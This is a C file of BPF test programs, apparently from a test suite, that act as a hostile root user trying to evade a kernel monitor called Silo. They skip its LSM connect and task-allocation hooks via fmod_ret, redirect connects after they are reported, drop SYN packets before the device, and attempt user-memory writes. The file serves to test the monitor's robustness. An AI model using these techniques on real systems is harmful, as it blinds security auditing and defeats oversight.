// The BPF programs a hostile root loads to skip, blind or bend Silo's reports, one per build:
//   clang -O2 -g -target bpf -D__TARGET_ARCH_arm64 -DA_<NAME> -c bpf-attacks.c -o <name>.o
// Each one is loaded and attached with bpftool by guest-attacks.sh, which records what the
// verifier, libbpf or the kernel answered.
#include <linux/bpf.h>
#include <linux/in.h>
#include <bpf/bpf_endian.h>
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>

char LICENSE[] SEC("license") = "GPL";

#ifdef A_FMODRET_CONNECT
/* Make security_socket_connect return at once, so that no LSM hook (Silo's last) runs. The
 * verifier allows fmod_ret on any security_* function; a value other than 0 skips the function
 * and becomes connect()'s error. */
SEC("fmod_ret/security_socket_connect")
int BPF_PROG(skip_connect, void *sock, void *address, int addrlen, int ret)
{
	return -1;
}
#endif

#ifdef A_FMODRET_TASK_ALLOC
/* Skip the LSM's task_alloc, where Silo gives each process its serial number. */
SEC("fmod_ret/security_task_alloc")
int BPF_PROG(skip_task_alloc, void *task, unsigned long clone_flags, int ret)
{
	return 0;
}
#endif

#ifdef A_FMODRET_SILO_WRITE
/* Skip Silo's own write report: not a security_* function, nor on the error injection list. */
SEC("fmod_ret/__silo_write")
int BPF_PROG(skip_silo_write, unsigned int kind, void *inode, unsigned int aux32, int ret)
{
	return 1;
}
#endif

#ifdef A_FMODRET_FSYNC
/* Skip vfs_fsync_range, where the sync report is made. */
SEC("fmod_ret/vfs_fsync_range")
int BPF_PROG(skip_fsync, void *file, long long start, long long end, int datasync, int ret)
{
	return 0;
}
#endif

#ifdef A_FENTRY_SILO_EMIT
/* Watch Silo's report function (fentry only reads its arguments). */
SEC("fentry/__silo_name")
int BPF_PROG(watch_silo_name, unsigned int kind, void *inode, void *dir, void *name)
{
	return 0;
}
#endif

#ifdef A_FEXIT_TCP_CONNECT
SEC("fexit/tcp_connect")
int BPF_PROG(watch_tcp_connect, void *sk, int ret)
{
	return 0;
}
#endif

#ifdef A_TP_EXEC
/* A tracepoint program beside Silo's process report: through perf and tracefs. */
SEC("tp/sched/sched_process_exec")
int watch_exec_tp(void *ctx)
{
	return 0;
}
#endif

#ifdef A_RAWTP_EXEC
SEC("raw_tp/sched_process_exec")
int watch_exec_raw(void *ctx)
{
	return 0;
}
#endif

#ifdef A_TPBTF_EXEC
SEC("tp_btf/sched_process_exec")
int BPF_PROG(watch_exec_btf, void *p, int old_pid, void *bprm)
{
	return 0;
}
#endif

#ifdef A_LSM_CONNECT
/* A BPF LSM program that denies connects: needs CONFIG_BPF_LSM. */
SEC("lsm/socket_connect")
int BPF_PROG(lsm_connect, void *sock, void *address, int addrlen, int ret)
{
	return -1;
}
#endif

#ifdef A_KPROBE_SILO
/* A kprobe on Silo's report function, which bpf_override_return could make skip. */
SEC("kprobe/__silo_write")
int kprobe_silo(void *ctx)
{
	return 0;
}
#endif

#ifdef A_WRITE_USER
/* bpf_probe_write_user, which lockdown's integrity mode refuses. */
SEC("raw_tp/sys_enter")
int write_user(struct bpf_raw_tracepoint_args *ctx)
{
	char x = 0;

	bpf_probe_write_user((void *)0x1000, &x, 1);
	return 0;
}
#endif

#ifdef A_CGROUP_CONNECT4
/* Rewrite every connect to 1.1.1.1:80 into 1.0.0.1:80, after Silo's LSM connect report saw the
 * first address: the report at tcp_connect and the packet carry the second. */
SEC("cgroup/connect4")
int redirect(struct bpf_sock_addr *ctx)
{
	if (ctx->user_ip4 == bpf_htonl(0x01010101) && ctx->user_port == bpf_htons(80))
		ctx->user_ip4 = bpf_htonl(0x01000001);
	return 1;
}
#endif

#ifdef A_SKB_DROP
/* Drop every TCP SYN to port 81 as it leaves the cgroup: a local drop after the socket's
 * report, before the device. */
SEC("cgroup_skb/egress")
int drop81(struct __sk_buff *skb)
{
	__u8 h[40];

	if (bpf_skb_load_bytes(skb, 0, h, sizeof(h)))
		return 1;
	if ((h[0] >> 4) == 4 && h[9] == IPPROTO_TCP && h[22] == 0 && h[23] == 81 && (h[33] & 0x12) == 0x02)
		return 0;
	return 1;
}
#endif
